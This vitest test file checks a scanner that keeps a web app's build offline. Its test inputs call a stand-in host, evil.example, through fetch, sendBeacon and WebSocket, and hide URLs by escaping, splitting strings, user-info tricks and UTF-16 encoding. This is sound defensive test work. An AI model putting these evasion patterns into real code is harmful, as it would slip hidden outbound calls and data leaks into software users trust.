import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { scan, STUB_MARKERS } from './check-offline.mjs';
import { STUB_STATION } from '../src/core/stub';
import { STUB_AUDIO_MARK } from '../src/core/stub-radio';

// Scratch under the worktree's .tmp/, never /tmp.
const SCRATCH = join(import.meta.dirname, '..', '.tmp');

function dist(files) {
  mkdirSync(SCRATCH, { recursive: true });
  const d = mkdtempSync(join(SCRATCH, 'offline-'));
  for (const [name, body] of Object.entries(files)) writeFileSync(join(d, name), body);
  return d;
}

describe('check-offline: the stub never ships (review N11)', () => {
  it('a dist/ holding the stub station, the practice tone or the capture_audio marker fails', () => {
    expect(STUB_MARKERS).toContain(STUB_STATION);
    expect(STUB_MARKERS.some((m) => STUB_AUDIO_MARK.includes(m))).toBe(true);
    for (const body of [`x="${STUB_STATION}"`, 'y="a practice tone"', `z=${JSON.stringify(STUB_AUDIO_MARK)}`, '"\\u0041AM491"']) {
      expect(scan(dist({ 'a.js': body })).hits.map((h) => h.why), body).toContain('the stub core is in the build');
    }
    expect(scan(dist({ 'a.js': 'ok="AAM492"' })).hits).toEqual([]);
  });
});

describe('check-offline', () => {
  it("passes the core's WebSocket and the W3C namespace names", () => {
    const d = dist({ 'a.js': 'y="http://www.w3.org/2000/svg";z="ws://127.0.0.1:4101/ws"' });
    expect(scan(d).hits).toEqual([]);
  });
  it('refuses http to 127.0.0.1 on any port: the app uses relative paths', () => {
    for (const u of ['http://127.0.0.1:4101/', 'http://127.0.0.1/', 'https://127.0.0.1:8443/x']) {
      expect(scan(dist({ 'a.js': `"${u}"` })).hits.length, u).toBe(1);
    }
  });
  it('fails on any outside http or https URL, in text or binary', () => {
    const d = dist({ 'a.js': 'fetch("https://fonts.example.com/x.css")', 'b.woff2': Buffer.from([0, 1, ...Buffer.from('http://cdn.example.net/'), 2]) });
    expect(scan(d).hits.map((h) => h.file).sort()).toEqual(['a.js', 'b.woff2']);
  });
  it('a lookalike of 127.0.0.1 is not local', () => {
    const d = dist({ 'a.js': '"http://127.0.0.1.example.com/"' });
    expect(scan(d).hits.length).toBe(1);
  });
});

describe('check-offline, hardened (N5)', () => {
  const hits = (body, name = 'a.js') => scan(dist({ [name]: body })).hits;
  it('user-info hiding another host is a hit', () => {
    expect(hits('"http://127.0.0.1:x@evil.example/"').length).toBeGreaterThan(0);
    expect(hits('"https://127.0.0.1@evil.example/"').length).toBeGreaterThan(0);
  });
  it('ws and wss: only ws://127.0.0.1:4101', () => {
    expect(hits('"ws://127.0.0.1:4101/ws"')).toEqual([]);
    expect(hits('"ws://127.0.0.1:4102/ws"').length).toBe(1);
    expect(hits('"wss://127.0.0.1:4101/ws"').length).toBe(1);
    expect(hits('"ws://evil.example/ws"').length).toBe(1);
  });
  it('other schemes with // are hits', () => {
    expect(hits('"ftp://files.example/x"').length).toBe(1);
  });
  it('protocol-relative //host in url(), import(), from, src= and @import', () => {
    expect(hits('a{background:url(//cdn.example/x.png)}', 'a.css').length).toBeGreaterThan(0);
    expect(hits("a{src:url('//cdn.example/f.woff2')}", 'a.css').length).toBeGreaterThan(0);
    expect(hits('import("//cdn.example/m.js")').length).toBeGreaterThan(0);
    expect(hits('import x from "//cdn.example/m.js"').length).toBeGreaterThan(0);
    expect(hits('<script src="//cdn.example/m.js"></script>', 'index.html').length).toBeGreaterThan(0);
    expect(hits('@import "//cdn.example/x.css";', 'a.css').length).toBeGreaterThan(0);
  });
  it('JSON-escaped, \\u-escaped, \\x-escaped and HTML-entity schemes', () => {
    expect(hits('{"u":"https:\\/\\/evil.example\\/x"}', 'a.json').length).toBeGreaterThan(0);
    expect(hits('"\\u0068ttps://evil.example/"').length).toBeGreaterThan(0);
    expect(hits('"\\x68ttps://evil.example/"').length).toBeGreaterThan(0);
    expect(hits('<a href="https&#58;&#47;&#47;evil.example/">', 'index.html').length).toBeGreaterThan(0);
  });
  it('a minified switch label `case ws:return` is code, not a URL (W1); a bare scheme still fails', () => {
    expect(hits('switch(a){case ws:return 1;case http:return 4}')).toEqual([]);
    expect(hits('x="https:evil.example"').length).toBeGreaterThan(0);
    expect(hits('x="ws:evil.example"').length).toBeGreaterThan(0);
    expect(hits('y=a?ws:evil').length).toBeGreaterThan(0);
  });
  it('a minified comparison ternary `===ws:id.` is code, not a URL; every other bare scheme still fails', () => {
    expect(hits('function Yx(e,n){return n.type==="guide"?e.screen===ws:n.type==="back"?e.screen==="guide":!1}')).toEqual([]);
    expect(hits('x=e.screen===ws:n.type===1')).toEqual([]);
    expect(hits('x=e.screen!==ws:n.type===1')).toEqual([]);
    expect(hits('x=e.screen==ws:n.type!=1')).toEqual([]);
    for (const body of ['x=ws:host', 'x=wss:evil.example', 'x="ws:x"', 'x=a?ws:host', 'x=a?ws:evil', 'x=a===ws:host', 'x="a===ws:n.type==="', 'x=a===ws:evil.example/x']) {
      expect(hits(body).length, body).toBeGreaterThan(0);
    }
  });
  it('W1 review leftover 2: the switch-label exception is pinned to `{case ws:` and the like', () => {
    // What React's bundle has, and its neighbours in minified code: still let through.
    expect(hits('switch(od()){case ws:return 1;case Ao:return 4}')).toEqual([]);
    expect(hits('switch(a){case 1:break;case http:x=2;break}')).toEqual([]);
    expect(hits('switch(a){default:f()}case ws:e=1')).toEqual([]);
    // A string that says it, or anything that is not that exact label: a hit.
    for (const body of [
      'x="case ws:host"',
      "x='case ws:evil.example'",
      'x=`case https:evil.example`',
      'x=" case ws:host"',
      'x="a;case ws:evil.example"',
      'x={case ws:evil.example}',
      'x;case ws://evil.example',
      'notcase ws:evil',
      'showcase ws:evil',
      'a.case ws:evil',
      'x;CASE ws:evil',
      'x;Case ws:evil',
      'x;case  ws:evil',
      'x;case\tws:evil',
      'x;case\nws:evil',
      'else ws:evil',
      'return ws:evil',
      'x;case ws:evil@host',
      'x;case ws:evil:4101',
      'x;case ws:evil/x',
      'x;case ws:evil?q',
      'x;case ws:evil#f',
    ]) expect(hits(body).length, body).toBeGreaterThan(0);
  });
  it('a scheme built from pieces', () => {
    expect(hits('fetch("https:"+"//evil.example/")').length).toBeGreaterThan(0);
    expect(hits("fetch('http' + 's://evil.example/')").length).toBeGreaterThan(0);
    expect(hits('new WebSocket("ws"+"://evil.example/")').length).toBeGreaterThan(0);
  });
  it('a URL stored as UTF-16LE is found', () => {
    expect(hits(Buffer.from('x https://evil.example/ y', 'utf16le'), 'a.bin').length).toBeGreaterThan(0);
  });
  it("OFL.txt may name the licence's FAQ; no other file may", () => {
    expect(hits('available with a FAQ at: http://scripts.sil.org/OFL', 'OFL.txt')).toEqual([]);
    expect(hits('"http://scripts.sil.org/OFL"', 'a.js').length).toBe(1);
    expect(hits('see https://evil.example/', 'OFL.txt').length).toBe(1);
  });
  it('the built dist/ passes, with the CSP and OFL.txt in it', () => {
    const d = join(import.meta.dirname, '..', 'dist');
    const r = scan(d);
    expect(r.hits).toEqual([]);
    const html = readFileSync(join(d, 'index.html'), 'utf8');
    expect(html).toContain('http-equiv="Content-Security-Policy"');
    expect(html).toContain("connect-src ws://127.0.0.1:4101 'self';");
    expect(html).not.toContain('unsafe-inline');
    expect(readFileSync(join(d, 'OFL.txt'), 'utf8')).toContain('SIL Open Font License');
  });
});

describe('check-offline, second round (delta review)', () => {
  const hits = (body, name = 'a.js') => scan(dist({ [name]: body })).hits;
  it('G18: user-info in ws:// fails, even to the core', () => {
    for (const u of ['ws://a@127.0.0.1:4101/ws', 'ws://a:b@127.0.0.1:4101/ws', 'ws://:b@127.0.0.1:4101/ws']) {
      expect(hits(`"${u}"`).length, u).toBeGreaterThan(0);
    }
  });
  it('fetch, sendBeacon and other calls with //host', () => {
    expect(hits('fetch("//evil.example/x")').length).toBeGreaterThan(0);
    expect(hits('navigator.sendBeacon("//evil.example/b",d)').length).toBeGreaterThan(0);
    expect(hits("new EventSource('//evil.example/e')").length).toBeGreaterThan(0);
    expect(hits('x="//evil.example"').length).toBeGreaterThan(0);
  });
  it('srcset with a protocol-relative candidate', () => {
    expect(hits('<img srcset="a.png 1x, //evil.example/b.png 2x">', 'index.html').length).toBeGreaterThan(0);
    expect(hits('<img srcset="//evil.example/b.png 2x">', 'index.html').length).toBeGreaterThan(0);
  });
  it('backslashes for slashes, and a scheme with no slashes', () => {
    expect(hits('fetch("https:\\\\evil.example/")').length).toBeGreaterThan(0);
    expect(hits('fetch("https:/\\evil.example/")').length).toBeGreaterThan(0);
    expect(hits('fetch("https:evil.example/")').length).toBeGreaterThan(0);
    expect(hits('new WebSocket("ws:evil.example")').length).toBeGreaterThan(0);
  });
  it('a URL stored as UTF-16BE is found', () => {
    const le = Buffer.from('x https://evil.example/ y', 'utf16le');
    expect(hits(Buffer.from(le).swap16(), 'a.bin').length).toBeGreaterThan(0);
  });
  it('the OFL allowance holds only at dist/OFL.txt, not another OFL.txt', () => {
    const d = dist({});
    mkdirSync(join(d, 'sub'));
    writeFileSync(join(d, 'sub', 'OFL.txt'), 'FAQ at: http://scripts.sil.org/OFL');
    writeFileSync(join(d, 'OFL.txt'), 'FAQ at: http://scripts.sil.org/OFL');
    expect(scan(d).hits.map((h) => h.file)).toEqual(['sub/OFL.txt']);
  });
  it('plain words that only look like schemes are not hits', () => {
    expect(hits('a="http:";b=x.protocol==="https:";c="ws:"')).toEqual([]);
  });
});

describe('check-offline, W2 review N4: the switch-label exception holds only outside strings', () => {
  const hits = (body, name = 'a.js') => scan(dist({ [name]: body })).hits;
  it("React's own label still passes, in a .js file", () => {
    expect(hits('switch(od()){case ws:return 1;case Ao:return 4}')).toEqual([]);
    expect(hits('function f(a){switch(a){case http:x=2;break;case ws:return 1}}')).toEqual([]);
  });
  it('the same label inside a string, template, regex or comment is a hit', () => {
    for (const body of [
      'x="a;case ws:evil"',
      "x='{case ws:evil'",
      'x=`};case wss:evil`',
      'x=`${y};case ws:evil`',
      'x=/;case ws:evil/',
      '/* ;case ws:evil */x=1',
      '// ;case ws:evil\nx=1',
      'f("a;case ws:evil",1)',
      'x="\\u0022;case \\u0077s:evil\\u0022"',
      'x="\\";case ws:evil"',
    ]) expect(hits(body).length, body).toBeGreaterThan(0);
  });
  it('outside JavaScript (css, html, json, a font) the exception never holds', () => {
    for (const name of ['a.css', 'index.html', 'a.json', 'a.woff2', 'a.txt']) {
      expect(hits('switch(a){case ws:return 1}', name).length, name).toBeGreaterThan(0);
    }
  });
});

